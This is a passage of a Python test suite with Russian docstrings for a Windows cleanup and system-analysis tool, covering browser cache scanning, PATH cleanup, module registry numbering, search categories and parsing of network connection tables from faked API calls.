    assert not scanutil.is_browser_userdata(r'C:\Users\u\AppData\Local\Temp\places.sqlite')


@test
def t_browsers_module():
    """Проверка чистки браузеров: browsers.scan_browsers.

    На пустом профиле находок нет; кэши Chrome (Cache, Code Cache,
    GPUCache) находятся, Login Data и Preferences не трогаются, а
    Snapshots не входит в корни профилей chromium_profile_roots.
    """
    from modules import browsers
    tmp = tempfile.mkdtemp(prefix='dc_br_')
    try:
        app = make_app(tmp)
        prof = os.path.join(tmp, 'profile')
        app.expander.profile_paths = lambda: [prof]
        assert browsers.scan_browsers(app) == []
        ud = os.path.join(prof, 'AppData', 'Local', 'Google', 'Chrome', 'User Data')
        pd = os.path.join(ud, 'Default')
        for seg in ('Cache', 'Code Cache', 'GPUCache'):
            os.makedirs(os.path.join(pd, seg), exist_ok=True)
        with open(os.path.join(pd, 'Cache', 'blob'), 'wb') as f:
            f.write(b'x' * 512)
        roots = browsers.chromium_profile_roots(os.path.join(prof, 'AppData', 'Local', 'Google', 'Chrome'),
                                                'User Data')
        assert any(r.endswith('Default') for r in roots), roots
        assert os.path.join(ud, 'Snapshots') not in roots
        fs_out = browsers.scan_browsers(app)
        targets = [f.target for f in fs_out]
        assert any(t.endswith('Code Cache') for t in targets), targets
        assert not any('Login Data' in t or 'Preferences' in t for t in targets)
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_browsers_old_versions():
    """Проверка старых версий браузеров: browsers.scan_browsers.

    При подменённом LOCALAPPDATA помечается только старая версия Chrome
    120.0.1000.10 с риском medium, новая 121.0.2000.20 не находится.
    """
    from modules import browsers
    tmp = tempfile.mkdtemp(prefix='dc_bv_')
    old_local = os.environ.get('LOCALAPPDATA')
    try:
        app = make_app(tmp)
        prof = os.path.join(tmp, 'profile')
        os.environ['LOCALAPPDATA'] = os.path.join(prof, 'AppData', 'Local')
        appdir = os.path.join(prof, 'AppData', 'Local', 'Google', 'Chrome', 'Application')
        old = os.path.join(appdir, '120.0.1000.10')
        new = os.path.join(appdir, '121.0.2000.20')
        os.makedirs(old, exist_ok=True)
        os.makedirs(new, exist_ok=True)
        with open(os.path.join(old, 'chrome.dll'), 'wb') as f:
            f.write(b'x' * 1024)
        app.expander.profile_paths = lambda: [prof]
        out = browsers.scan_browsers(app)
        olds = [f for f in out if f.target == old]
        news = [f for f in out if f.target == new]
        assert olds and not news, [f.target for f in out]
        assert olds[0].risk == 'medium'
    finally:
        if old_local is None:
            os.environ.pop('LOCALAPPDATA', None)
        else:
            os.environ['LOCALAPPDATA'] = old_local
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_envcheck_path_logic():
    """Проверка чистки PATH: envcheck.clean_path_value/entry_is_dead.

    Мёртвый путь удаляется с сохранением живого и переменной
    %JAVA_HOME%, дубликат схлопывается в один; entry_is_dead отличает
    мёртвый путь от переменной, split_entries пропускает пустые
    элементы.
    """
    from modules import envcheck
    live = r'C:\Windows\system32'
    dead = r'C:\gone\dir'
    dupe = live
    varkeep = r'%JAVA_HOME%\bin'
    raw = f'{live};{dead};{dupe};{varkeep}'
    cleaned, removed = envcheck.clean_path_value(raw, exists_fn=lambda p: p == live)
    assert dead in removed
    assert live in cleaned and varkeep in cleaned
    assert cleaned.count(live) == 1
    assert envcheck.entry_is_dead(dead)
    assert not envcheck.entry_is_dead(varkeep)
    assert envcheck.split_entries('a;;b') == ['a', 'b']


@test
def t_envcheck_module():
    """Проверка модуля переменных окружения: envcheck.scan_env_errors.

    Реестр подменяется фейком (реальная машина с мёртвыми путями в PATH
    не должна ломать тест): на чистом окружении — пустой список; с
    exists_fn, всегда отрицающим существование, — тоже пустой (записи
    только с %переменными%); мёртвый абсолютный путь даёт одну отчётную
    находку path_fix.
    """
    from modules import envcheck
    tmp = tempfile.mkdtemp(prefix='dc_env_')
    try:
        app = make_app(tmp)
        # Имена переменных заведомо несуществующие: на Windows expandvars
        # разворачивает %SystemRoot%/%JAVA_HOME%, если они есть в окружении
        # машины, и тест перестаёт быть детерминированным.
        state = {
            ('HKCU\\Environment', 'Path'): r'%DEEPCLEAN_FAKE_HOME%\bin;%DEEPCLEAN_FAKE_ROOT%\system32',
            ('HKCU\\Environment', 'TEMP'): r'%DEEPCLEAN_FAKE_TMP%\Local\Temp',
            ('HKCU\\Environment', 'TMP'): r'%DEEPCLEAN_FAKE_TMP%\Local\Temp',
        }
        orig_qv = winregapi.query_value
        orig_nt = envcheck.NT

        def fake_query_value(key, name, wow64=0):
            """Фейковый winregapi.query_value: значения из state, иначе отказ."""
            if (key, name) in state:
                return state[(key, name)]
            raise winregapi.RegError('нет такого значения')

        winregapi.query_value = fake_query_value
        envcheck.NT = True
        try:
            assert envcheck.scan_env_errors(app) == []
            assert envcheck.scan_env_errors(app, exists_fn=lambda p: False) == []
            # Мёртвый абсолютный путь в PATH — ровно одна отчётная находка.
            state[('HKCU\\Environment', 'Path')] = \
                os.path.join(tmp, 'gone', 'dir') + ';' + r'%DEEPCLEAN_FAKE_HOME%\bin'
            out = envcheck.scan_env_errors(app)
            assert len(out) == 1 and out[0].action == 'report' and out[0].module == 'M78'
            assert out[0].extra.get('mode') == 'path_fix'
        finally:
            winregapi.query_value = orig_qv
            envcheck.NT = orig_nt
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_svcapi_config_layout():
    """Проверка раскладки QUERY_SERVICE_CONFIGW: смещения полей.

    Смещения dwStartType (4), lpBinaryPathName, dwTagId и lpDisplayName
    меняются с разрядностью процесса (указатель 8 или 4 байта) и
    совпадают с Win32-раскладкой структуры.
    """
    from core import svcapi
    import ctypes
    ps = ctypes.sizeof(ctypes.c_void_p)
    cfg = svcapi.QUERY_SERVICE_CONFIGW
    off = cfg.lpBinaryPathName.offset
    assert off == (16 if ps == 8 else 12), off
    assert cfg.dwStartType.offset == 4
    assert cfg.dwTagId.offset == (32 if ps == 8 else 20), cfg.dwTagId.offset
    assert cfg.lpDisplayName.offset == (56 if ps == 8 else 36), cfg.lpDisplayName.offset


@test
def t_com_thread_local():
    """Проверка потоковой инициализации COM: com.init/uninit_thread.

    На NT _com_alive возвращает булево значение и uninit_thread не
    падает; вне Windows init возвращает False и COM не поднимается.
    """
    from core import com
    if com.NT:
        assert com._com_alive() is False or com._com_alive() is True
        com.uninit_thread()
    else:
        assert com.init() is False
        assert com._com_alive() is False
        com.uninit_thread()


@test
def t_excludes_flow():
    """Проверка потока исключений: add_excludes/is_excluded/Engine.

    Добавленный каталог и всё внутри него исключается (включая вложенные
    файлы), соседний путь — нет; повторное добавление не считается,
    движок пропускает находку со статусом 'skipped'.
    """
    from core.actions import Engine
    from core.model import Finding
    tmp = tempfile.mkdtemp(prefix='dc_ex_')
    try:
        app = make_app(tmp)
        inner = os.path.join(tmp, 'keepme')
        os.makedirs(inner, exist_ok=True)
        assert app.is_excluded(inner) is False
        n = app.add_excludes([inner])
        assert n == 1
        assert app.is_excluded(os.path.join(inner, 'sub', 'file.dat'))
        assert app.is_excluded(inner)
        assert not app.is_excluded(os.path.join(tmp, 'other'))
        assert app.settings.get('excludes')
        dup = app.add_excludes([inner])
        assert dup == 0
        eng = Engine(app)
        f = Finding(module='M01', kind='file', target=os.path.join(inner, 'x.tmp'), action='delete')
        st = eng.execute(f)
        assert st.get('status') == 'skipped', st
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_engine_browser_guard():
    """Проверка защиты данных браузера в движке: Engine.execute.

    Удаление Login Data профиля Chrome через SimpleNamespace-заглушку
    app пропускается со статусом 'skipped' и пояснением про защиту.
    """
    from types import SimpleNamespace
    from core.actions import Engine
    from core.model import Finding
    app = SimpleNamespace(is_excluded=lambda p: False, dry_run=True)
    eng = Engine(app)
    f = Finding(module='M20', kind='file',
                target=r'C:\Users\u\AppData\Local\Google\Chrome\User Data\Default\Login Data',
                action='delete')
    st = eng.execute(f)
    assert st.get('status') == 'skipped', st
    assert 'защищены' in st.get('info', '')


@test
def t_disk_filter():
    """Проверка фильтра дисков: AppCore.set_disk_filter.

    Сырые имена ('c', 'D:', мусор, пустая строка) нормализуются в
    множество {'C', 'D'}; пустой фильтр сбрасывается без ошибки.
    """
    tmp = tempfile.mkdtemp(prefix='dc_df_')
    try:
        app = make_app(tmp)
        assert app.set_disk_filter(['c', 'D:', 'xy', '']) == {'C', 'D'}
        assert app.disk_filter == {'C', 'D'}
        assert app.set_disk_filter([]) is None or app.set_disk_filter([]) == set()
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


def _t_scanner_com_cleanup_and_cancel_impl():
    """Проверка сканера на фейковом приложении: scan_modules_async.

    Тестовый модуль-заглушка вызывается ровно один раз, результат
    пустой и без ошибок; COM-очистка после рабочего потока не падает,
    stop_event присутствует для отмены.

    БЕЗ @test (v3.7.7): функция выполняется ТОЛЬКО в дочернем процессе
    через _run_test_isolated — жёсткий native-краш не роняет гейт.
    """
    from core import scanner
    from core.progress import NullProgress
    calls = []

    class FakeApp:
        """Фейковое приложение для _t_scanner_com_cleanup_and_cancel_impl.

        Имитирует атрибуты, требуемые scan_modules_async: silent,
        progress, stop_event и is_excluded (ничего не исключает).
        """
        silent = True
        progress = NullProgress()
        stop_event = __import__('threading').Event()

        def is_excluded(self, p):
            """Заглушка проверки исключений: ничего не исключено.

            Любой путь считается разрешённым для сканирования.
            """
            return False

    mod = {'key': 'TST', 'id': 'TST', 'name': 'test', 'scan': lambda app: calls.append(1) or []}
    res, errors = scanner.scan_modules_async(FakeApp(), [mod])
    assert res['TST'] == [] and not errors
    assert calls == [1]


@test
def t_registry_83_modules():
    """Проверка непрерывной нумерации модулей: M01-M95.

    Ключи идут строго по порядку без пропусков; у каждого модуля
    callable scan, корректные level и risk, clean отсутствует или
    callable; модули M79-M94 зарегистрированы (3.8.8: +M93/M94).
    """
    keys = [m['key'] for m in MODULES]
    assert keys == ['M%02d' % i for i in range(1, 101)], 'нумерация модулей должна быть M01-M95 без пропусков'
    for m in MODULES:
        assert callable(m['scan']), m['key']
        assert m['level'] in (1, 2, 3) and m['risk'] in ('low', 'medium', 'high')
        assert m['clean'] is None or callable(m['clean'])
    for key in ('M79', 'M80', 'M81', 'M82', 'M83', 'M84', 'M85', 'M86', 'M87', 'M88',
                'M89', 'M90', 'M91', 'M92', 'M93', 'M94', 'M95',
                'M96', 'M97', 'M98', 'M99', 'M100'):
        assert key in {m['key'] for m in MODULES}


@test
def t_search_categories_valid():
    """Проверка категорий поиска: search.CATEGORIES.

    Категорий не менее 100, slug уникальны, и все ключи модулей из
    категорий существуют в реестре MODULES.
    """
    from core import search
    assert len(search.CATEGORIES) >= 100
    slugs = set()
    for c in search.CATEGORIES:
        assert c['slug'] not in slugs, c['slug']
        slugs.add(c['slug'])
        for k in c['mods']:
            assert k in {m['key'] for m in MODULES}, (c['slug'], k)


@test
def t_search_resolve_aliases_and_modules():
    """Проверка разбора запросов поиска: search.resolve_spec.

    Русские алиасы и ключ модуля M43 резолвятся в slug, неизвестное
    слово 'чепуха' возвращается отдельно; 'все' даёт все категории,
    смешанный регистр и подчёркивания тоже работают.
    """
    from core import search
    cats, unknown = search.resolve_spec('temp,кэши,браузеры,M43,чепуха')
    assert [c['slug'] for c in cats] == ['temp', 'caches', 'browsers', 'mod:M43']
    assert unknown == ['чепуха']
    cats, unknown = search.resolve_spec('все')
    assert len(cats) == len(search.CATEGORIES) and not unknown
    cats, _ = search.resolve_spec('кэши браузеров,кэши игр,кэши разработчика,пустые папки,'
                                  'входящие соединения,цифровые подписи,старые логи,учётные записи')
    assert [c['slug'] for c in cats] == ['browsers', 'games', 'dev', 'empty-folders', 'ports', 'apps',
                                         'old-logs', 'accounts']
    cats, _ = search.resolve_spec('DuplicateS;ПУСТЫЕ_ПАПКИ')
    assert [c['slug'] for c in cats] == ['duplicates', 'empty-folders']


@test
def t_search_run_on_fake_app():
    """Проверка запуска поиска: search.run_search.

    По запросу temp+recycle-bin сканируется хотя бы один модуль; каждая
    категория результата содержит поля title, count и size.
    """
    from core import search
    tmp = tempfile.mkdtemp(prefix='dc_search_')
    try:
        app = make_app(tmp)
        result = search.run_search(app, 'temp,recycle-bin')
        assert result['scanned_mods'], 'хотя бы один модуль должен быть отсканирован'
        assert all('title' in c and 'count' in c and 'size' in c for c in result['categories'])
        total = sum(c['count'] for c in result['categories'])
        assert total >= 0
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_fullscan_sections_cover_all():
    """Проверка покрытия секциями полного скана: FULLSCAN_SECTIONS.

    Секции покрывают модули M01-M87 и M90-M95 ровно по одному разу
    (монитор M88 и аудит приложений M89 — интерактивные, не входят);
    M79 относится к секции сети, M80 — приложений, M81 — системы,
    M82 — мусора, M83 — диска и файлов, M84 — приложений (остатки
    удалённых программ), M85 — системы (гибернация), M86 — безопасности
    (онлайн-базы угроз), M87 — диска и файлов (артефакты виртуальных
    машин), M90-M92 — безопасности (защитный комплекс ИБ).
    """
    from core import fullscan
    covered = [k for _t, keys in fullscan.FULLSCAN_SECTIONS for k in keys]
    assert sorted(covered) == ['M%02d' % i for i in range(1, 88)] + ['M90', 'M91', 'M92', 'M93', 'M94', 'M95'], \
        'секции должны покрывать M01-M87 и M90-M95 по одному разу'
    assert fullscan.section_of('M79') == 'Сеть'
    assert fullscan.section_of('M80') == 'Приложения и программы'
    assert fullscan.section_of('M81') == 'Система и компоненты'
    assert fullscan.section_of('M82') == 'Мусор и следы'
    assert fullscan.section_of('M83') == 'Диск и файлы'
    assert fullscan.section_of('M84') == 'Приложения и программы'
    assert fullscan.section_of('M87') == 'Диск и файлы'
    for key in ('M90', 'M91', 'M92', 'M94', 'M95'):
        assert fullscan.section_of(key) == 'Безопасность и угрозы', key
    assert fullscan.section_of('M93') == 'Мусор и следы', 'M93'


@test
def t_fullscan_run_and_stats():
    """Полный скан и статистика: ГЕРМЕТИЧНЫЙ прогон конвейера (v3.8.1).

    Раньше на Windows был SKIP: run_full_scan пошёл бы по РЕАЛЬНОЙ системе
    (все модули, все диски — минуты живых данных). Теперь реестр модулей на
    время теста подменяется компактным набором: два рабочих модуля в разных
    секциях с известными находками, admin- и opt_in-модули. Проверяется сам
    конвейер: findings_map с '_elapsed', пустые ошибки, честные пропуски по
    правам (admin/opt_in) и секционная статистика count/size/deletable/high.
    Реальный полный прогон остаётся ручным (--full-scan).
    """
    import modules as mods_pkg
    from core import fullscan
    tmp = tempfile.mkdtemp(prefix='dc_full_')
    try:
        app = make_app(tmp)
        real_mods = mods_pkg.MODULES
        fake_mods = [
            {'id': 'M01', 'key': 'M01', 'name': 'Тест-мусор', 'level': 1, 'admin': False,
             'risk': 'low', 'opt_in': False,
             'scan': lambda a: [Finding(module='M01', kind='file', target='C:\\junk\\a.tmp',
                                        size=100, action='delete')]},
            {'id': 'M28', 'key': 'M28', 'name': 'Тест-угроза', 'level': 2, 'admin': False,
             'risk': 'high', 'opt_in': False,
             'scan': lambda a: [Finding(module='M28', kind='file', target='C:\\x\\bad.exe',
                                        size=10, risk='high', action='quarantine')]},
            {'id': 'M99', 'key': 'M99', 'name': 'Админ-модуль', 'level': 2, 'admin': True,
             'risk': 'low', 'opt_in': False, 'scan': lambda a: []},
            {'id': 'M98', 'key': 'M98', 'name': 'Опциональный', 'level': 3, 'admin': False,
             'risk': 'high', 'opt_in': True, 'scan': lambda a: []},
        ]
        mods_pkg.MODULES = fake_mods
        try:
            findings_map, errors, skipped = fullscan.run_full_scan(app)
        finally:
            mods_pkg.MODULES = real_mods
        assert isinstance(findings_map, dict) and isinstance(errors, dict)
        assert '_elapsed' in findings_map
        assert errors == {}, errors
        assert 'M01' in findings_map and 'M28' in findings_map
        assert 'M99' in skipped and 'M98' in skipped, skipped
        stats = fullscan.section_stats(findings_map)
        assert len(stats) == len(fullscan.FULLSCAN_SECTIONS)
        assert all('count' in s and 'size' in s and 'deletable' in s for s in stats)
        by_title = {s['title']: s for s in stats}
        junk = by_title['Мусор и следы']
        assert junk['count'] == 1 and junk['size'] == 100 and junk['deletable'] == 100, junk
        sec = by_title['Безопасность и угрозы']
        assert sec['count'] == 1 and sec['high'] == 1 and sec['deletable'] == 0, sec
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_netanalysis_ipv6_str():
    """Проверка форматирования IPv6: netanalysis.ipv6_str.

    Loopback даёт '::1', адреса с нулями сжимаются ('2001:db8::1',
    'fe80::1234'), несжимаемый адрес печатается всеми группами.
    """
    from modules import netanalysis as na
    assert na.ipv6_str(bytes([0] * 15 + [1]) ) == '::1'
    full = bytes([0x20, 0x01, 0x0d, 0xb8, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 1])
    assert na.ipv6_str(full) == '2001:db8::1'
    assert na.ipv6_str(bytes([0xfe, 0x80] + [0] * 12 + [0x12, 0x34])) == 'fe80::1234'
    nosquash = bytes([0x20, 0x01, 0x0d, 0xb8, 1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12])
    assert na.ipv6_str(nosquash) == '2001:db8:102:304:506:708:90a:b0c'


@test
def t_netanalysis_classify_and_private():
    """Проверка классификации соединений и приватных адресов: classify.

    Состояния сокетов и порты дают listen/outgoing/incoming/other;
    частные IPv4 (192.168, 10, 172.20) и IPv6 (::1, fe80) распознаются,
    публичные 8.8.8.8 и 2001:db8::1 — нет.
    """
    from modules import netanalysis as na

    class Row:
        """Фейковая строка таблицы соединений для t_netanalysis_classify_and_private.

        Несёт только state и local_port — поля, читаемые
        netanalysis.classify при классификации TCP/UDP.
        """
        def __init__(self, state, lport):
            """Строка-заглушка соединения: состояние и локальный порт.

            Имитирует запись таблицы соединений для проверки classify.
            """
            self.state = state
            self.local_port = lport

    def wire(p):
        """Перевод порта в сетевой порядок байт (big-endian).

        Имитирует значение порта из wire-формата таблицы TCP.
        """
        return ((p & 0xFF) << 8) | ((p >> 8) & 0xFF)

    assert na.classify(Row(2, wire(80)), True, 4) == 'listen'
    assert na.classify(Row(5, wire(52344)), True, 4) == 'outgoing'
    assert na.classify(Row(5, wire(443)), True, 4) == 'incoming'
    assert na.classify(Row(3, wire(52344)), True, 4) == 'outgoing'
    assert na.classify(Row(4, wire(8080)), True, 4) == 'incoming'
    assert na.classify(Row(11, wire(52344)), True, 4) == 'other'
    assert na.classify(Row(0, wire(53)), False, 4) == 'listen'
    assert na.is_private_ip('192.168.1.5', 4)
    assert na.is_private_ip('10.0.0.1', 4)
    assert na.is_private_ip('172.20.1.1', 4)
    assert not na.is_private_ip('8.8.8.8', 4)
    assert not na.is_private_ip('bad-ip', 4)
    assert na.is_private_ip('::1', 6)
    assert na.is_private_ip('fe80::1', 6)
    assert not na.is_private_ip('2001:db8::1', 6)


@test
def t_netanalysis_group_by_process():
    """Проверка группировки соединений по процессам: group_by_process.

    Для srv.exe считаются listen=1 и incoming=1, для cli.exe —
    outgoing=1 с удалённым узлом (8.8.8.8, 443) в remotes.
    """
    from modules import netanalysis as na
    conns = [
        {'proto': 'tcp', 'fam': 4, 'local': '0.0.0.0', 'lport': 80, 'remote': '1.2.3.4', 'rport': 52344,
         'state': 'ESTAB', 'dir': 'incoming', 'pid': 10, 'exe': r'C:\srv.exe', 'proc': 'srv.exe'},
        {'proto': 'tcp', 'fam': 4, 'local': '0.0.0.0', 'lport': 81, 'remote': '*', 'rport': 0,
         'state': 'LISTEN', 'dir': 'listen', 'pid': 10, 'exe': r'C:\srv.exe', 'proc': 'srv.exe'},
        {'proto': 'tcp', 'fam': 4, 'local': '0.0.0.0', 'lport': 52344, 'remote': '8.8.8.8', 'rport': 443,
         'state': 'ESTAB', 'dir': 'outgoing', 'pid': 20, 'exe': r'C:\bin\cli.exe', 'proc': 'cli.exe'},
    ]
    procs = na.group_by_process(conns)
    by_name = {p['proc']: p for p in procs}
    assert by_name['srv.exe']['listen'] == 1 and by_name['srv.exe']['incoming'] == 1
    assert by_name['cli.exe']['outgoing'] == 1
    assert ('8.8.8.8', 443) in by_name['cli.exe']['remotes']


@test
def t_appanalysis_classify_file():
    """Проверка классификации файлов приложений: _classify_file.

    Cache и Code Cache — 'cache', logs — 'logs', Temp — 'temp',
    Minidumps — 'dumps', Installer — 'installers'; бинарники и слишком
    глубокие пути без depth_up не классифицируются.
    """
    from modules import appanalysis as aa
    assert aa._classify_file(r'C:\App\Data\Cache\data.bin') == 'cache'
    assert aa._classify_file(r'C:\App\Data\Code Cache\x') == 'cache'
    assert aa._classify_file(r'C:\App\logs\app.log') == 'logs'
    assert aa._classify_file(r'C:\App\Temp\~tmp') == 'temp'
    assert aa._classify_file(r'C:\App\Minidumps\crash.dmp') == 'dumps'
    assert aa._classify_file(r'C:\App\Installer\setup.msi') == 'installers'
    assert aa._classify_file(r'C:\App\bin\program.exe') is None
    assert aa._classify_file(r'C:\App\very\deep\nested\long\path\to\Some\Normal\file.bin', depth_up=3) is None


@test
def t_appanalysis_versions_and_similar():
    """Проверка версий и похожих приложений: find_versions/find_similar.

    Три версии app-1.0.0/1.2.0/2.0.0 внутри Tool дают одну запись; при
    пороге 0.8 похожие имена Tool/Tool1 связываются, TotalUnrelated —
    нет.
    """
    from modules import appanalysis as aa
    apps = [
        {'name': 'Tool', 'path': r'C:\Tool', 'root': 'C:', 'size': 100, 'files': 1,
         'cats': {}, 'exe': '',
         'children': {r'C:\Tool': ['app-1.0.0', 'app-1.2.0', 'app-2.0.0']}},
        {'name': 'Solo', 'path': r'C:\Solo', 'root': 'C:', 'size': 50, 'files': 1,
         'cats': {}, 'exe': '', 'children': {}},
    ]
    vers = aa.find_versions(apps)
    assert len(vers) == 1 and vers[0]['app'] == 'Tool'
    assert len(vers[0]['versions']) == 3
    apps2 = apps + [
        {'name': 'Tool1', 'path': r'C:\Tool1', 'root': 'C:', 'size': 80, 'files': 1,
         'cats': {}, 'exe': '', 'children': {}},
        {'name': 'TotalUnrelated', 'path': r'C:\TotalUnrelated', 'root': 'C:', 'size': 1, 'files': 1,
         'cats': {}, 'exe': '', 'children': {}},
    ]
    similar = aa.find_similar(apps2, threshold=0.8)
    assert any(p['a'] == 'Tool' and p['b'] == 'Tool1' for p in similar)
    assert not any(p['b'] == 'TotalUnrelated' for p in similar)


@test
def t_sysinventory_filetime():
    """Проверка конвертации FILETIME: inv.filetime_to_unix.

    Нулевой FILETIME даёт 0.0; 1 января 2025 UTC конвертируется точно
    (погрешность менее 1 секунды).
    """
    from modules import sysinventory as inv

    class FT:
        """Фейковая структура FILETIME для t_sysinventory_filetime.

        Подменяет ctypes-структуру с dwLowDateTime/dwHighDateTime,
        передаваемую в filetime_to_unix для конвертации времени.
        """
        def __init__(self, low, high):
            """Заглушка структуры FILETIME из двух dword-частей.

            Хранит младшую и старшую половины 64-битного значения
            времени Windows.
            """
            self.dwLowDateTime = low
            self.dwHighDateTime = high

    assert inv.filetime_to_unix(FT(0, 0)) == 0.0
    import datetime
    dt = datetime.datetime(2025, 1, 1, tzinfo=datetime.timezone.utc)
    raw = int((dt.timestamp() + 11644473600) * 10 ** 7)
    ft = FT(raw & 0xFFFFFFFF, raw >> 32)
    assert abs(inv.filetime_to_unix(ft) - dt.timestamp()) < 1


@test
def t_sysinventory_scan_non_nt():
    """Проверка инвентаризации системы вне NT: scan_inventory.

    Результат — список; на не-Windows список пуст.
    """
    tmp = tempfile.mkdtemp(prefix='dc_inv_')
    try:
        app = make_app(tmp)
        from modules import sysinventory as inv
        out = inv.scan_inventory(app)
        assert isinstance(out, list)
        if not inv.NT:
            assert out == []
    finally:
        shutil.rmtree(tmp, ignore_errors=True)


@test
def t_netanalysis_rows_proto():
    """Герметичная проверка протокола iphlpapi: netanalysis._rows (v3.8.3).

    Регрессия 3.7.4–3.8.2: GetExtendedTcpTable/GetExtendedUdpTable имеют
    ШЕСТЬ параметров (буфер, размер, bOrder, AF, класс таблицы, резерв),
    а вызов передавал пять без bOrder — аргументы съезжали на слот
    (ulAf получал класс таблицы), настоящий API возвращал ошибку 87,
    и сетевые таблицы на Windows молча были пустыми. Фейковая нативная
    функция воспроизводит протокол iphlpapi ровно в шести аргументах
    и записывает их; отдельные проверки закрепляют настоящие значения
    перечислений iphlpapi и размеры/выравнивание строк OWNER_MODULE —
    включая dwFlags у UDP-строк (3.8.2 читала их без флагов: sizeof
    был 152/168 вместо 160/176, и все UDP-строки после первой
    разбирались со сдвигом). Работает на любой платформе.
    """
    import ctypes as _ct
    from modules import netanalysis as na
    from modules import netports as np_mod
    calls = []

    def wire(p):
        """Порт в сетевом порядке байт (big-endian), как в нативной таблице."""
        return ((p & 0xFF) << 8) | ((p >> 8) & 0xFF)

    # ── настоящие значения перечислений iphlpapi (iprtrmib.h) ──
    assert np_mod.TCP_TABLE_OWNER_MODULE_ALL == 8, 'TCP_TABLE_OWNER_MODULE_ALL != 8'
    assert np_mod.UDP_TABLE_OWNER_MODULE == 2, 'UDP_TABLE_OWNER_MODULE != 2'
    assert na.TCP_TABLE_OWNER_MODULE_ALL == 8, 'netanalysis: TCP_TABLE_OWNER_MODULE_ALL != 8'
    assert na.UDP_TABLE_OWNER_MODULE == 2, 'netanalysis: UDP_TABLE_OWNER_MODULE != 2'

    # ── настоящие размеры/выравнивание строк OWNER_MODULE (ABI x64) ──
    assert _ct.sizeof(np_mod.TCPROW) == 160 and _ct.alignment(np_mod.TCPROW) == 8
    assert _ct.sizeof(np_mod.UDPROW) == 160 and _ct.alignment(np_mod.UDPROW) == 8
    assert _ct.sizeof(na.TCP6ROW) == 192 and _ct.alignment(na.TCP6ROW) == 8
    assert _ct.sizeof(na.UDP6ROW) == 176 and _ct.alignment(na.UDP6ROW) == 8

    def row_table(rows):
        """Собрать нативную таблицу: DWORD-счётчик, выравнивание, строки.

        Буфер заполняется маркером 0xFF — чтение со сдвигом (например,
        без выравнивания счётчика или с неверным sizeof строки) дало бы
        мусор вместо честных значений полей.
        """
        row_cls = type(rows[0])
        rs = _ct.sizeof(row_cls)
        align = _ct.alignment(row_cls) or 4
        head = ((4 + align - 1) // align) * align      # выровненное смещение 1-й строки
        total = head + rs * len(rows)
        raw = (_ct.c_ubyte * total)()
        _ct.memset(raw, 0xFF, total)
        _ct.memmove(_ct.addressof(raw), _ct.byref(_ct.c_ulong(len(rows))), _ct.sizeof(_ct.c_ulong))
        for i, r in enumerate(rows):
            _ct.memmove(_ct.addressof(raw) + head + i * rs, _ct.byref(r), rs)
        return raw, head, rs

    def make_fake(raw):
        total = _ct.sizeof(raw)

        def fake_get_table(p_table, p_size, order, af_, table_class_, reserved):
            """Фейковый GetExtendedTcp/UdpTable: протокол iphlpapi в 6 аргументах."""
            calls.append((order, af_, table_class_, reserved))
            if not p_table:
                p_size._obj.value = total             # фаза 1: требуемый размер
                return 0
            _ct.memmove(p_table, raw, total)          # фаза 2: сами данные
            return 0
        return fake_get_table

    # ── IPv4: TCPROW из netports (то, что читает _tcp_rows(AF_INET)) ──
    row = np_mod.TCPROW()
    row.state = 2                       # TCP_LISTEN
    row.local_addr = 0x0100007F         # младший байт — первый октет: 127.0.0.1
    row.local_port = wire(31337)        # подозрительный порт в wire-формате
    row.remote_addr = 0
    row.remote_port = wire(0)
    row.pid = 4711
    raw, head, rs = row_table([row])
    rows = na._rows(make_fake(raw),
                    na.TCP_TABLE_OWNER_MODULE_ALL, np_mod.TCPROW, na.AF_INET)
    assert len(rows) == 1, rows
    assert int(rows[0].state) == 2 and int(rows[0].pid) == 4711
    assert na.ntohs(int(rows[0].local_port)) == 31337
    assert na.ip_dword_str(int(rows[0].local_addr)) == '127.0.0.1'
    # все шесть аргументов на месте: bOrder=0, AF_INET, класс 8, резерв 0
    assert calls == [(0, na.AF_INET, na.TCP_TABLE_OWNER_MODULE_ALL, 0)] * 2, calls

    # ── IPv4 UDP: ДВЕ строки UDPROW — регрессия dwFlags (sizeof 160) ──
    u1, u2 = np_mod.UDPROW(), np_mod.UDPROW()
    u1.local_addr, u1.local_port, u1.pid = 0, wire(31337), 4711
    u2.local_addr, u2.local_port, u2.pid = 0x0100007F, wire(4444), 4712
    raw_u, head_u, rs_u = row_table([u1, u2])
    calls.clear()
    rows_u = na._rows(make_fake(raw_u),
                      na.UDP_TABLE_OWNER_MODULE, np_mod.UDPROW, na.AF_INET)
    assert len(rows_u) == 2, rows_u
    assert na.ntohs(int(rows_u[0].local_port)) == 31337 and int(rows_u[0].pid) == 4711
    assert na.ntohs(int(rows_u[1].local_port)) == 4444 and int(rows_u[1].pid) == 4712, \
        'вторая UDP-строка разобрана со сдвигом (регрессия dwFlags)'
    assert calls == [(0, na.AF_INET, na.UDP_TABLE_OWNER_MODULE, 0)] * 2, calls

    # ── IPv6: локальная TCP6ROW (то, что читает _tcp_rows(AF_INET6)) ──
    row6 = na.TCP6ROW()
    row6.state = 2
    row6.local_port = wire(4444)
    row6.remote_addr = (_ct.c_ubyte * 16)(*([0x20, 0x01, 0x0d, 0xb8] + [0] * 11 + [1]))
    raw6, head6, rs6 = row_table([row6])
    rows6 = na._rows(make_fake(raw6),
                     na.TCP_TABLE_OWNER_MODULE_ALL, na.TCP6ROW, na.AF_INET6)
    assert len(rows6) == 1
    assert int(rows6[0].state) == 2
    assert na.ntohs(int(rows6[0].local_port)) == 4444
    assert na.ipv6_str(rows6[0].remote_addr) == '2001:db8::1'


@test
def t_netanalysis_scan_smoke():
    """Сетевой анализ M79: скан возвращает список (v3.8.3 — протокол исправлен).

    На Windows выполняется настоящий read-only прогон (TCP/UDP-таблицы,
    службы, автозагрузка, задачи планировщика) — до 3.8.3 вызов
    GetExtendedTcp/UdpTable был сдвинут на слот (пять аргументов вместо
    шести, см. t_netanalysis_rows_proto), API возвращал ошибку 87, и
    таблицы молча были пустыми. На не-Windows всё пусто.
    """
    tmp = tempfile.mkdtemp(prefix='dc_net_')
    try:
        app = make_app(tmp)
